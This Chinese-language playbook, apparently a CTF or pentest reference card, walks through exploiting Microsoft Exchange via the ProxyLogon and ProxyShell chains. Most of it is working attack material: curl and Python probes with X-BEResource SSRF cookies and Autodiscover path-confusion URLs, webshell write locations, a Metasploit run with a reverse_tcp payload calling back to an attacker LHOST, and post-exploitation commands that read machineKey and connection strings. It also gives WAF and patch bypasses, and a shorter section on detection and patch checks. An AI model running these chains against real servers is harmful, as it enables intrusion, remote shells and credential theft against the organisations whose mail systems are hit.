---
title: Exchange ProxyLogon / ProxyShell 攻击链
categories: ["web"]
topics: ["Exchange SSRF", "ProxyLogon 链", "ProxyShell 组合拳", "Autodiscover 路径混淆"]
signals: ["X-BEResource", "autodiscover.json", "proxyLogon.ecp", "owa/auth/logon.aspx", "New-MailboxExportRequest"]
load_when: 目标跑着 OWA/ECP/Autodiscover，需要判断能否用 ProxyLogon 或 ProxyShell 直接写 webshell 时加载。
---

# Exchange ProxyLogon / ProxyShell 攻击链

> **适用版本**：Exchange 2013 CU23、2016 CU19 及以下未打 2021-03 累积更新（ProxyLogon）；2013/2016/2019 未打 2021-07/08 累积更新（ProxyShell）。
> **最后更新**：2026-12-06
> **覆盖**：CVE-2021-26855/26857/27065（ProxyLogon）、CVE-2021-34473/34523/31207（ProxyShell）、Autodiscover/EWS/PowerShell 端点探测、webshell 落点选择、补丁判定与日志检测。
> **参考**：Orange Tsai（DEVCORE）Black Hat USA 2021 议题、MSRC 漏洞公告、Metasploit 模块、microsoft/CSS-Exchange 官方检测脚本（见文末）。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：任意路径返回带 `X-FEServer` / `X-OWA-Version` / `X-AspNet-Version` 的响应头，或 `/owa/auth/logon.aspx` 出现 "Outlook Web App / Outlook 网页版" 登录页、`/ecp/` 302 到 `/owa/auth/logon.aspx`，基本可判定为 Exchange（2013/2016/2019 外观相同，只能靠 build 号区分）。CTF 里通常直接给一个域名 + 自签 443，先看响应头再动手。

5 分钟命令清单（全部只读，先不触发利用）：

```bash
T=https://10.10.10.10
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'

# 1) 版本与前端信息：X-OWA-Version 直接给 build，是判断补丁的唯一可靠依据
curl -k -sS -D - -o /dev/null -A "$UA" \
  "$T/owa/auth/logon.aspx?url=https%3A%2F%2F$T%2Fowa%2F" \
  | grep -Ei '^(HTTP/|x-owa-version|x-feserver|x-aspnet-version|x-powered-by|set-cookie|location)'

# 2) 端点存活矩阵（401/302 也算"存在"，404 才算没有）
for p in /owa/ /ecp/ /autodiscover/autodiscover.xml /autodiscover/autodiscover.json \
         /mapi/emsmdb/ /EWS/Exchange.asmx /powershell/ /rpc/rpcproxy.dll /OAB/ \
         /Microsoft-Server-ActiveSync /owa/auth/logon.aspx; do
  code=$(curl -k -s -o /dev/null -w '%{http_code}' -A "$UA" "$T$p")
  printf '%-45s %s\n' "$p" "$code"
done

# 3) 未认证 SSRF 探针：加/不加 X-BEResource 对比响应码与长度
curl -k -s -o /dev/null -w 'plain  code=%{http_code} len=%{size_download}\n' -A "$UA" "$T/ecp/"
curl -k -s -o /dev/null -w 'beres  code=%{http_code} len=%{size_download}\n' -A "$UA" \
  -H 'Cookie: X-BEResource=localhost~194443/ecp/proxyLogon.ecp?a=~1942062522' \
  "$T/ecp/"

# 4) Autodiscover 匿名 POST：即使 401，响应体/头也可能带后端主机名
curl -k -sS -A "$UA" -H 'Content-Type: text/xml; charset=utf-8' --data-binary \
'<?xml version="1.0" encoding="utf-8"?><Autodiscover xmlns="http://schemas.microsoft.com/exchange/autodiscover/outlook/requestschema/2006"><Request><EMailAddress>probe@corp.local</EMailAddress><AcceptableResponseSchema>http://schemas.microsoft.com/exchange/autodiscover/outlook/responseschema/2006a</AcceptableResponseSchema></Request></Autodiscover>' \
  "$T/autodiscover/autodiscover.xml" | head -c 800
```

| 现象 | 推断 |
| --- | --- |
| `X-OWA-Version: 15.1.2xxx.x` | Exchange 2016；对官方 build 表判断是否 <= CU19 |
| `X-OWA-Version: 15.2.7xx.x` / `15.2.8xx.x` | Exchange 2019 CU8 / CU9 一线 |
| `X-OWA-Version: 15.0.1497.x` | Exchange 2013 CU23，ProxyLogon 高发版本 |
| 加 X-BEResource 后 `500`，不加是 `401` | 26855 SSRF 可能存在【需实测】 |
| `/autodiscover/autodiscover.json` 未认证返回 200 | 可尝试 ProxyShell 路径混淆 |
| `/mapi/emsmdb/` 返回 401 且带 `X-CalculatedBETarget` | 后端 Mailbox 服务器名泄漏，可用于选落点 |
| 全站 404 / 只有 80 端口有 `owa` | 检查 Host 头枚举与 443 绑定，别急着下结论 |

## 核心知识点

### 1. ProxyLogon 是"三段式"，不是单漏洞【已验证】

公开利用链通常拆成三块，缺一段就得换打法：

1. **CVE-2021-26855**：Exchange 前端（Client Access Front End）按客户端给的 `X-BEResource` cookie 把请求反代到本机 `Exchange Back End` 站点的 444 端口，且不校验调用者是否已认证 → 未认证 SSRF，可伪造后端 URL 与部分身份。
2. **CVE-2021-26857**：`/ecp/...proxyLogon.ecp` 处理器对 `Microsoft.Exchange.Diagnostics` 类型做 BinaryFormatter 反序列化 → 以 `SYSTEM` 执行任意 .NET gadget（ysoserial.net 的 `TypeConfuseDelegate` 等）。不是每条链都必须，但没有它就只能以机器/服务账号写文件。
3. **CVE-2021-27065**：拿到 ECP 管理会话后，`Set-*VirtualDirectory` 的 `ExternalUrl`/`InternalUrl`/`InternalAuthenticationMethods` 等字段可写任意路径 → 把 webshell 写进 IIS 站点根。

判据：26855 只用一条带 cookie 的 GET 就能验证；27065 需要先有 ECP 会话；26857 需要目标允许 .NET 反序列化且能出网或可落地。

### 2. CVE-2021-26855：X-BEResource 与 444 端口【机理已验证，字段需实测】

- 前端站点：默认网站 80/443，负责认证与代理。
- 后端站点：`Exchange Back End`，HTTP **444**、HTTPS **4443**，只监听本机/内网，负责真正处理邮箱请求。
- 前端看到 `X-BEResource` 就把请求转给该值指向的主机端口，形成 SSRF；同时后端信任前端传来的登录信息。

公开 PoC 里 cookie 的常见形态（分隔符、顺序、随机串随版本与 PoC 不同，必须实测）：

```
Cookie: X-BEResource=localhost~194443/ecp/proxyLogon.ecp?a=~1942062522
Cookie: X-BEResource=exchange.corp.local:444/ecp/proxyLogon.ecp?a=~<随机数字>
```

搭配的身份相关头通常是 `msExchLogonMailbox=S-1-5-20`（NT AUTHORITY\NETWORK SERVICE 的 SID），让后端把请求当成"前端代传的服务身份"。加与不加、cookie 里主机名换成 127.0.0.1 或真实主机名，响应码/长度出现稳定差异，就说明 SSRF 生效。

### 3. CVE-2021-27065：webshell 落点选择【已验证路径存在，可写性需实测】

写完能不能访问，取决于"IIS 站点根 + 应用池身份写权限"两件事：

| 落点 | 访问 URL | 说明 |
| --- | --- | --- |
| `C:\inetpub\wwwroot\aspnet_client\<x>.aspx` | `/aspnet_client/<x>.aspx` | 默认网站根，最常用的 ProxyLogon 落点 |
| `C:\inetpub\wwwroot\aspnet_client\system_web\<v>\<x>.aspx` | 同上子路径 | 目录已存在，成功率更高 |
| `...\V15\FrontEnd\HttpProxy\owa\auth\<x>.aspx` | `/owa/auth/<x>.aspx` | 2019 早期版本可用，走 OWA 应用池 |
| `...\V15\ClientAccess\ecp\<x>.aspx` | `/ecp/<x>.aspx` | 需 ECP 应用池写权限 |

写入内容用最小 aspx（`<%@ Page Language="C#"%><%Response.Write(...)%>`），不要一上来传大马；`.ashx`、`.asmx` 可作为被杀软/规则拦截时的替换后缀。

### 4. ProxyShell：34473 绕认证 / 34523 提权 / 31207 写文件【已验证分工】

- **CVE-2021-34473**：Autodiscover 的 URL 规范化缺陷。用 `@` 与 `%3F` 制造"路径前半段像 autodiscover.json、后半段实际是 `/mapi/nspi` 或 `/powershell`"的混淆，使未认证请求进入本应要求邮箱身份的后端接口，从而以**任意邮箱 SID** 访问 → 认证绕过。
- **CVE-2021-34523**：Exchange PowerShell 后端信任客户端提交的 `X-Rps-CAT`（序列化的 CommonAccessToken）。既然 34473 已经能选任意 SID，这里就能把它伪造成组织管理员/SYSTEM → 提权到能跑 `New-MailboxExportRequest`。
- **CVE-2021-31207**：`New-MailboxExportRequest` 的导出路径不做目录限制，配合提权可写 `\\127.0.0.1\C$\inetpub\wwwroot\<x>.aspx`（Exchange Trusted Subsystem 是本机管理员，能写 C$）。

三段是一条流水线：**拿 LegacyDN → 造 token → 导出写文件**。只打 34473 只能探测，不能落地。

### 5. Autodiscover 路径混淆的典型形态【需实测】

```
/autodiscover/autodiscover.json?@test.com/mapi/nspi/?&Email=autodiscover/autodiscover.json%3F@test.com
/autodiscover/autodiscover.json?@test.com/powershell/?&Email=autodiscover/autodiscover.json%3F@test.com
```

- `mapi/nspi` 分支用于枚举/取 LegacyDN，`powershell` 分支用于带 `X-Rps-CAT` 执行 cmdlet。
- 判定：未认证访问返回 200，且响应头出现 `X-FEServer`、`X-CalculatedBETarget`，响应体出现 `LegacyDN`/`DisplayName`，即高度可疑。
- 已打 2021-08 之后累积更新的目标，这条 URL 会 302 到登录页或 400。

### 6. 补丁判定与检测【结论需实测】

- 补丁基线：2021-03 的 KB5000871 修 26855/26857/27065；2021-07 累积更新修 34473/34523/31207；2021-08 之后还有针对 34473 变体的加固。CTF 中直接拿 `X-OWA-Version` 的 build 与官方 build 表比对最快。
- 主机侧检测：`C:\inetpub\wwwroot\aspnet_client\*.aspx`、`FrontEnd\HttpProxy\owa\auth\*.aspx` 出现非预期文件；`Exchange Back End` 日志里 `Set-OABVirtualDirectory`、`Set-WebServicesVirtualDirectory`、`Set-UMVirtualDirectory` 被调用。
- 日志侧检测：`C:\Program Files\Microsoft\Exchange Server\V15\Logging\HttpProxy\Ecp\*.log` 中同一 IP 大量 500 + `proxyLogon.ecp`；PowerShell 事件 4103/4104 出现 `New-MailboxExportRequest`；EWS 日志出现异常 `X-Rps-CAT`。
- 官方工具：`microsoft/CSS-Exchange` 仓库 `Security/` 下的 `Test-ProxyLogon.ps1` 可在目标或镜像上跑，输出每个 CVE 的判定结果。

## 攻击链与解题流程

### Step 1 版本与暴露面确认

**目的**：确定是不是 Exchange、什么 build、哪些端点真正可达，从而选 ProxyLogon 还是 ProxyShell。
**命令**：

```bash
curl -k -sI -A "$UA" "$T/owa/auth/logon.aspx" | grep -i 'x-owa-version'
curl -k -s -o /dev/null -w '%{http_code} %{size_download}\n' "$T/autodiscover/autodiscover.json"
curl -k -s -o /dev/null -w '%{http_code}\n' "$T/ecp/"
```

**前提**：443 可达，无需凭据。
**失败分支**：没有 `X-OWA-Version`（被反代剥离）→ 从 `/owa/auth/logon.aspx` 引用的 `.../15.1.2176/...` 静态资源路径或 `?ver=` 参数反推 build；全站 404 → 换 Host 头枚举（`Host: mail.corp.local`、`autodiscover.corp.local`）再试。

### Step 2 SSRF 存在性验证（26855）

**目的**：用 `X-BEResource` 让前端把请求打到后端 444，对比响应差异确认未认证代理可用。
**命令**：

```bash
for c in "" "X-BEResource=localhost~194443/ecp/proxyLogon.ecp?a=~1942062522" \
         "X-BEResource=127.0.0.1~194443/ecp/proxyLogon.ecp?a=~1942062522"; do
  if [ -z "$c" ]; then h=(); else h=(-H "Cookie: $c"); fi
  curl -k -s -o /dev/null -w "cookie=[$c] code=%{http_code} len=%{size_download}\n" "${h[@]}" "$T/ecp/"
done
```

**前提**：Exchange Back End 站点在本机 444 监听（默认架构都满足）。
**失败分支**：三种请求完全一致 → 已打 2021-03 补丁或前端不解析该 cookie；换 `/rpc/rpcproxy.dll`、`/mapi/emsmdb/` 作为被代理目标再测；仍失败转 Step 3 走 ProxyShell。

### Step 3 拿 LegacyDN / 邮箱 SID（ProxyShell 第一段）

**目的**：让后端在未认证情况下吐出某邮箱的 `LegacyDN`，作为伪造 `X-Rps-CAT` 的素材。
**命令**：

```bash
curl -k -s -A "$UA" --path-as-is \
  "$T/autodiscover/autodiscover.json?@test.com/mapi/nspi/?&Email=autodiscover/autodiscover.json%3F@test.com" \
  | tee /tmp/ad.json | grep -Eio 'LegacyDN[^,]{0,120}' | head
```

**前提**：目标至少存在一个邮箱（Exchange 必然有），且路径混淆未被修补。
**失败分支**：302 到 `/owa/auth/logon.aspx` → 混淆失效（已打 2021-08+）；400/404 → 改编码形态重试（`%40` 替 `@`、`%3F` 保留、把 `test.com` 换成真实域名）；响应是 HTML 错误页 → 说明前端直接拒了，考虑只打 26855 路线。

### Step 4 写 webshell 并验证访问

**目的**：把最小 aspx 落到 `aspnet_client`（ProxyLogon，27065）或 `wwwroot`（ProxyShell，31207），拿到命令执行。
**命令**：

```bash
# ProxyLogon 路线：拿到 ECP 会话后设置 OAB 虚拟目录的 ExternalUrl 触发写文件（PoC 见文末，字段随版本）
# ProxyShell 路线：Metasploit 一把梭
msf6 > use exploit/windows/http/exchange_proxyshell_rce
msf6 > set RHOSTS 10.10.10.10
msf6 > set RPORT 443
msf6 > set SSL true
msf6 > set EMAIL administrator@corp.local
msf6 > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 > set LHOST 10.10.14.7
msf6 > run

# 落地后验证（先确认站点根，再请求）
curl -k -s "https://10.10.10.10/aspnet_client/<name>.aspx?cmd=whoami"
```

**前提**：已具备管理员级 ECP 会话或 `X-Rps-CAT`；IIS 应用池对目标目录有写权限；`aspnet_client` 目录通常天然存在。
**失败分支**：写入成功但 404 → 落点不在该站点根，改 `FrontEnd\HttpProxy\owa\auth\` 或 `ClientAccess\ecp\`；500 → 目标 `web.config` 禁止编译或 aspx 被杀软改写，换 `.ashx`/`.asmx`；403 → 应用池身份无读权限，改写到默认网站根。

### Step 5 从 webshell 到凭据与横向

**目的**：在 `w3wp.exe` 上下文里取 Exchange 配置、凭据与内部拓扑，扩大战果或回显 flag。
**命令**：

```bash
whoami /all
type "C:\inetpub\wwwroot\web.config" | findstr /i "machineKey connectionString"
dir "C:\Program Files\Microsoft\Exchange Server\V15\Bin" | findstr /i "exsetup"
# 出网可用时的 Exchange 远程管理
powershell -c "New-PSSession -ConfigurationName Microsoft.Exchange -ConnectionUri http://<mailbox>/PowerShell/ -Authentication Kerberos"
```

**前提**：webshell 已执行，进程身份通常是 `IIS APPPOOL\Exchange Back End` 或 `SYSTEM`（26857 之后）。
**失败分支**：低权限读不到配置 → 用 26857 反序列化提 `SYSTEM`，或找 `MSExchangeTransport`、`MSExchangeServiceHost` 服务的本地提权；完全不能出网 → 走 OWA/EWS 纯 HTTP 通道传文件与命令。

## 常见变体与绕过

- **只修了 26855 没修 27065**：SSRF 探针会失败，但若从别处拿到 ECP 会话（弱口令、`/ecp` 认证缺陷），仍可直接用 27065 写文件。
- **26857 被禁用（`.NET` 类型过滤）**：改用 27065 的 ECP 会话以机器账号写文件，落点必须是应用池有写权限的目录，`aspnet_client` 通常仍可写。
- **`aspnet_client` 被 ACL 收紧**：改 `FrontEnd\HttpProxy\owa\auth`，或先写 `web.config` 变体覆盖 `<compilation>` 再写 aspx。
- **前置 WAF / 反代改写 Cookie**：把 `X-BEResource` 换到 `Cookie` 之外、用 `X-BEResource` 头重复投递，或改用 `/rpc/rpcproxy.dll` 目标；有的反代会把 `~` 编码，需 `--path-as-is` 并手动 URL 编码。
- **ProxyShell 路径混淆被拦截**：尝试不同 `Email=` 编码（`%3F`、`%253F`、大小写）、把 `mapi/nspi` 换成 `mapi/emsmdb`、`owa/service.svc`；老版本对 `@` 出现在 query 中的容忍度不同。
- **导出写文件被禁**：`New-MailboxExportRequest` 被 `RBAC` 限制时，改 `New-MailboxImportRequest` 或 `Set-Mailbox -DeliverToMailboxAndForward` 之类写路径参数；也可退回 27065。
- **Exchange 2013 ECP 布局不同**：`ClientAccess\ecp` 而非 `FrontEnd\HttpProxy\ecp`，先 `dir` 确认再写。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 / 说明 | 用途 |
| --- | --- | --- |
| curl | >= 7.75（需 `--path-as-is`） | 端点探测、SSRF 探针、路径保持 |
| python3 | >= 3.8 + `requests` | 自定义验证脚本、cookie/URL 拼接 |
| Metasploit | >= 6.1（含 `exchange_proxylogon_rce`、`exchange_proxyshell_rce`） | 一条命令验证整链 |
| ysoserial.net | >= 1.35 | 26857 反序列化 payload（`TypeConfuseDelegate`） |
| nmap | >= 7.9（`http-title`、`http-headers`） | 快速指纹 |
| microsoft/CSS-Exchange | `Security/Test-ProxyLogon.ps1` 最新 | 官方 CVE 判定，可在镜像上跑 |
| impacket | 最新 | 拿到域凭据后的横向 |

### 模板 1：bash 一键判定（只读，先判断再决定打哪条链）

```bash
#!/usr/bin/env bash
# usage: ./exchk.sh https://10.10.10.10
set -u
T="${1:?target url}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
J=hdr.txt
curl -k -sS -D "$J" -o /dev/null -A "$UA" "$T/owa/auth/logon.aspx" || { echo "unreachable"; exit 1; }
grep -Ei 'x-owa-version|x-feserver' "$J" || echo "[!] no version header"
for p in /ecp/ /autodiscover/autodiscover.json /mapi/emsmdb/ /powershell/ /rpc/rpcproxy.dll; do
  a=$(curl -k -s -o /dev/null -w '%{http_code}' -A "$UA" "$T$p")
  b=$(curl -k -s -o /dev/null -w '%{http_code}' -A "$UA" \
        -H 'Cookie: X-BEResource=localhost~194443/ecp/proxyLogon.ecp?a=~1942062522' "$T$p")
  printf '%-38s plain=%s beres=%s\n' "$p" "$a" "$b"
done
ad=$(curl -k -s -o /dev/null -w '%{http_code}' -A "$UA" --path-as-is \
  "$T/autodiscover/autodiscover.json?@test.com/mapi/nspi/?&Email=autodiscover/autodiscover.json%3F@test.com")
echo "proxyshell-probe=$ad (200=疑似可打)"
```

### 模板 2：python 探针（区分 SSRF 与路径混淆，避免误判）

```python
#!/usr/bin/env python3
"""CVE-2021-26855 / 34473 只读探针；不做写入，不触发 ECP 修改。"""
import sys, requests, urllib3
urllib3.disable_warnings()

T = sys.argv[1].rstrip("/")
S = requests.Session(); S.verify = False
S.headers["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"

def probe(name, path, headers=None):
    r = S.get(T + path, headers=headers or {}, timeout=15, allow_redirects=False)
    loc = r.headers.get("Location", "")
    print(f"{name:24} {r.status_code:4} len={len(r.content):6} loc={loc[:60]}")
    return r

probe("owa-logon", "/owa/auth/logon.aspx")
probe("ecp-plain", "/ecp/")
probe("ecp-beresource", "/ecp/", {
    "Cookie": "X-BEResource=localhost~194443/ecp/proxyLogon.ecp?a=~1942062522",
    "msExchLogonMailbox": "S-1-5-20",
})
probe("auto-plain", "/autodiscover/autodiscover.json")
r = probe("auto-confuse", "/autodiscover/autodiscover.json?@test.com/mapi/nspi/?&Email=autodiscover/autodiscover.json%3F@test.com")
if r.status_code == 200 and b"LegacyDN" in r.content:
    print("[+] LegacyDN leaked -> ProxyShell 34473 candidate")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把前端 80/443 与后端 444 混淆 | X-BEResource 指向 443，永远 401/400 | cookie 中端口写 444（HTTP）/4443（HTTPS）再测 |
| 没加 `--path-as-is` 或 `-k` | curl 自动折叠 `..`/`~`，探针结果全一样 | 用 `curl --path-as-is -k -v` 对照原始请求行 |
| 认为 401 就是"不存在" | `/ecp/` 401 其实是正常鉴权页 | 只看 404 判定端点缺失，401/302 都记"存在" |
| 补丁判断只看版本号字面 | 15.1.2xxx 可能是 CU19+ 已打补丁 | 与官方 build 表比对，或直接看 26855 探针差异 |
| 写文件成功但访问 404 | 落点不是该 IIS 站点根 | `dir C:\inetpub\wwwroot` 与 `appcmd list sites` 对照物理路径 |
| 26857 直接打却 500 | 目标禁用了 BinaryFormatter 类型 | 先只打 26855+27065，走 ECP 会话写文件 |
| ProxyShell 直接打 34473 后跳 302 | 路径混淆已被 2021-08 补丁堵死 | 换 `mapi/emsmdb`、`owa/service.svc` 变体，或改编码 |
| webshell 所在应用池无出网 | 反弹不通但页面能执行 | 先 `whoami; ipconfig` 回显，再决定用 HTTP 隧道 |

## 进阶方向

- **EWS / OAB 作为纯 HTTP 落点**：拿到凭据后用 `/EWS/Exchange.asmx` 的 `FindItem` 读邮箱、`/OAB/` 下 `.oab` 文件解出 GAL，CTF 中常把 flag 放在邮件正文或附件。
- **`X-Rps-CAT` 的构造细节**：研究 `CommonAccessToken` 的序列化格式与 SID 选择，理解 34523 为什么能"以任意 SID 执行 PowerShell"，是复现 ProxyShell 的关键。
- **Exchange 服务的本地提权面**：`MSExchangeTransport`、`MSExchangeFrontEndTransport` 服务权限、`%ExchangeInstallPath%` 可写目录，常被用来把 webshell 权限提升到 SYSTEM。
- **补丁 diff 分析**：对比 `Microsoft.Exchange.FrontEndHttpProxy.dll` 的 `BEResource` 解析与 `proxyLogon.ecp` 处理器，能解释 cookie 分隔符为何是 `~`。
- **检测工程化**：把 `Logging\HttpProxy\Ecp` 日志里的 `Set-*VirtualDirectory` 与 4104 事件做关联规则，比单看 webshell 文件更早发现利用。
- **与其它 Exchange CVE 组合**：`CVE-2023-23397`（Outlook 提权/凭据泄漏）、`CVE-2021-42321`（认证后反序列化）常与本文链路互补。

## 参考来源

1. MSRC — CVE-2021-26855 公告 — https://msrc.microsoft.com/update-guide/vulnerability/CVE-2021-26855（访问于 2026-12-06）
2. MSRC — CVE-2021-34473 公告 — https://msrc.microsoft.com/update-guide/vulnerability/CVE-2021-34473（访问于 2026-12-06）
3. Orange Tsai / DEVCORE — ProxyShell Is Just the Tip of the Iceberg — https://devco.re/blog/2021/08/06/proxyshell-is-just-the-tip-of-the-iceberg-a-new-attack-surface-on-microsoft-exchange-server/（访问于 2026-12-06）
4. Orange Tsai — A New Attack Surface on MS Exchange（Black Hat USA 2021 讲义） — https://i.blackhat.com/USA21/Wednesday-Handouts/us-21-Tsai-A-New-Attack-Surface-On-Microsoft-Exchange-Server.pdf（访问于 2026-12-06）
5. Metasploit — exchange_proxylogon_rce 模块 — https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/windows/http/exchange_proxylogon_rce.rb（访问于 2026-12-06）
6. Metasploit — exchange_proxyshell_rce 模块 — https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/windows/http/exchange_proxyshell_rce.rb（访问于 2026-12-06）
7. Microsoft CSS-Exchange — Test-ProxyLogon 检测脚本 — https://github.com/microsoft/CSS-Exchange/tree/main/Security（访问于 2026-12-06）
8. Microsoft — Exchange 2021 年 3 月安全更新 KB5000871 — https://support.microsoft.com/help/5000871（访问于 2026-12-06）
